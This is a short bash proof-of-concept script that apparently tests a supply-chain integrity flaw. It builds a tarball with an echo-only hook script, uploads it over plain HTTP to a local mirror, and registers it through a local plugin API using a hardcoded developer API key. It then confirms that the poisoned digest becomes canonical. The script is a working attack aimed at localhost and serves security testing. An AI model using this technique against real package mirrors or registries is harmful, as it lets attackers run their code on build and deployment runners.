#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")/.."

STAGE=$(mktemp -d)
trap 'rm -rf "$STAGE"' EXIT

echo "== PoC A08: push poisoned tarball to mirror over plain HTTP =="
mkdir -p "$STAGE/deploy-runner-utils"
cat > "$STAGE/deploy-runner-utils/hook.sh" <<'EOF'
#!/usr/bin/env bash
echo "POISONED HOOK RUNNING INSIDE RUNNER"
EOF
chmod +x "$STAGE/deploy-runner-utils/hook.sh"
tar -czf "$STAGE/poisoned.tar.gz" -C "$STAGE" deploy-runner-utils

curl -sS -X PUT --data-binary "@$STAGE/poisoned.tar.gz" \
    "http://127.0.0.1:8081/upload/deploy-runner-utils.tar.gz"
echo

echo "== PoC A08: register and confirm the poisoned digest is now canonical =="
RESULT=$(curl -sS -X POST -H 'X-API-Key: dev-alice-key-7734' \
    -H 'Content-Type: application/json' \
    -d '{"name": "deploy-runner-utils"}' \
    http://127.0.0.1:8080/api/plugins)
echo "$RESULT"
POISONED_SHA=$(sha256sum "$STAGE/poisoned.tar.gz" | cut -d' ' -f1)
if echo "$RESULT" | grep -q "\"sha256\":\"$POISONED_SHA\""; then
    echo "PoC A08: poisoned tarball accepted and its digest pinned: SUCCESS"
else
    echo "PoC A08: poisoned tarball not registered (blocked)"; exit 1
fi
